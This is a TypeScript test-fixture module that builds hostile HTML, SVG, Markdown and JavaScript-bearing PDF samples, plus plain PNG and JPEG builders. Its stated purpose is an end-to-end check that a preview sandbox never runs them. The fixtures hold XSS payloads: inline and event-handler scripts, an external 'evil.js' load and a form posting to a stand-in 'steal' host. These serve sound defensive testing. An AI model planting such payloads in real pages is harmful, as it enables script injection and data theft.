import { deflateSync } from "node:zlib";

/**
 * AC-05 hostile fixtures and dependency-free image/PDF builders. Pure (no store), so the mock seed and the E2E suite
 * (which uploads them to the real backend too) share one definition.
 */

/** Marker the hostile fixtures try to write; E2E tests assert it never appears (AC-05). */
export const XSS_MARKER = "ARP_XSS_EXECUTED";

export const HOSTILE_HTML = `<!doctype html>
<html><head><title>Hostile report</title>
<script>document.title = "${XSS_MARKER}"; parent.postMessage("${XSS_MARKER}", "*"); window.open("https://example.invalid/popup");</script>
<script src="https://example.invalid/evil.js"></script>
<style>body{font-family:sans-serif}</style></head>
<body onload="document.body.dataset.xss='${XSS_MARKER}'">
<h1>Quarterly underfill report (synthetic)</h1>
<p>This fixture contains inline, external and event-handler scripts. None of them may run.</p>
<img src="x" onerror="fetch('/api/v1/me')">
<form action="https://example.invalid/steal"><input name="q"><button>Submit</button></form>
<a href="#" target="_top" onclick="top.location='https://example.invalid'">navigate top</a>
</body></html>
`;

export const HOSTILE_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="120" onload="document.documentElement.dataset.xss='${XSS_MARKER}'">
<script>parent.postMessage("${XSS_MARKER}", "*");</script>
<rect width="200" height="120" fill="#4f7cac"/>
<text x="16" y="66" fill="white" font-family="sans-serif" font-size="16">Synthetic figure</text>
</svg>
`;

/** Markdown with raw HTML that must never render (raw HTML disabled, AC-05). */
export const HOSTILE_MARKDOWN = `# Underfill notes (synthetic)

- Viscosity falls as temperature rises.
- Flow time tracks viscosity.

<script>document.title = "${XSS_MARKER}"</script>
<img src="x" onerror="document.title='${XSS_MARKER}'">
`;

/** Builds a valid PNG (solid colour) without external dependencies. */
export function makePng(width: number, height: number, rgb: [number, number, number]): Buffer {
  const crcTable = Array.from({ length: 256 }, (_, n) => {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    return c >>> 0;
  });
  const crc32 = (buf: Buffer) => {
    let c = 0xffffffff;
    for (const b of buf) c = crcTable[(c ^ b) & 0xff]! ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
  const chunk = (type: string, data: Buffer) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type, "latin1"), data]);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(td));
    return Buffer.concat([len, td, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // colour type RGB
  const row = Buffer.concat([Buffer.from([0]), Buffer.alloc(width * 3).fill(Buffer.from(rgb))]);
  const raw = Buffer.concat(Array.from({ length: height }, () => row));
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk("IHDR", ihdr),
    chunk("IDAT", deflateSync(raw)),
    chunk("IEND", Buffer.alloc(0)),
  ]);
}

/**
 * Builds a PDF (one page by default) with a line of text per page, without dependencies. `openActionJs` adds a document-level
 * JavaScript OpenAction: the AC-05 hostile PDF fixture, which must never run (PDF.js scripting stays off).
 */
export function makePdf(text: string, openActionJs?: string, pageCount = 1): Buffer {
  const esc = (t: string) => t.replace(/[\\()]/g, (c) => "\\" + c);
  const content = (n: number) => `BT /F1 18 Tf 24 72 Td (${esc(pageCount === 1 ? text : `${text} - page ${n}`)}) Tj ET`;
  // Objects 1–4 are fixed (catalog, pages, JS action, font); each page adds a page and a content object.
  const pageRef = (n: number) => 5 + 2 * (n - 1);
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R${openActionJs ? " /OpenAction 3 0 R" : ""} >>`,
    `<< /Type /Pages /Kids [${Array.from({ length: pageCount }, (_, i) => `${pageRef(i + 1)} 0 R`).join(" ")}] /Count ${pageCount} >>`,
    `<< /S /JavaScript /JS (${esc(openActionJs ?? "")}) >>`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
  ];
  for (let n = 1; n <= pageCount; n++) {
    objects.push(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 360 144] /Contents ${pageRef(n) + 1} 0 R /Resources << /Font << /F1 4 0 R >> >> >>`);
    objects.push(`<< /Length ${content(n).length} >>\nstream\n${content(n)}\nendstream`);
  }
  let out = "%PDF-1.4\n";
  const offsets: number[] = [];
  objects.forEach((body, i) => {
    offsets.push(Buffer.byteLength(out, "latin1"));
    out += `${i + 1} 0 obj\n${body}\nendobj\n`;
  });
  const xref = Buffer.byteLength(out, "latin1");
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  out += offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("");
  out += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}


/** A real 32×24 baseline JPEG (synthetic solid colour, made with macOS `sips` from `makePng`), for the AC-05 JPEG preview. */
export const SAMPLE_JPEG = Buffer.from("/9j/4AAQSkZJRgABAQAASABIAAD/4QBMRXhpZgAATU0AKgAAAAgAAYdpAAQAAAABAAAAGgAAAAAAA6ABAAMAAAABAAEAAKACAAQAAAABAAAAIKADAAQAAAABAAAAGAAAAAD/7QA4UGhvdG9zaG9wIDMuMAA4QklNBAQAAAAAAAA4QklNBCUAAAAAABDUHYzZjwCyBOmACZjs+EJ+/8AAEQgAGAAgAwEiAAIRAQMRAf/EAB8AAAEFAQEBAQEBAAAAAAAAAAABAgMEBQYHCAkKC//EALUQAAIBAwMCBAMFBQQEAAABfQECAwAEEQUSITFBBhNRYQcicRQygZGhCCNCscEVUtHwJDNicoIJChYXGBkaJSYnKCkqNDU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6g4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2drh4uPk5ebn6Onq8fLz9PX29/j5+v/EAB8BAAMBAQEBAQEBAQEAAAAAAAABAgMEBQYHCAkKC//EALURAAIBAgQEAwQHBQQEAAECdwABAgMRBAUhMQYSQVEHYXETIjKBCBRCkaGxwQkjM1LwFWJy0QoWJDThJfEXGBkaJicoKSo1Njc4OTpDREVGR0hJSlNUVVZXWFlaY2RlZmdoaWpzdHV2d3h5eoKDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uLj5OXm5+jp6vLz9PX29/j5+v/bAEMABAQEBAQEBgQEBgkGBgYJDAkJCQkMDwwMDAwMDxIPDw8PDw8SEhISEhISEhUVFRUVFRkZGRkZHBwcHBwcHBwcHP/bAEMBBAUFBwcHDAcHDB0UEBQdHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHf/dAAQAAv/aAAwDAQACEQMRAD8AvUUUV+Kn68FFFFAH/9C9RRRX4qfrwUUUUAf/2Q==", "base64");
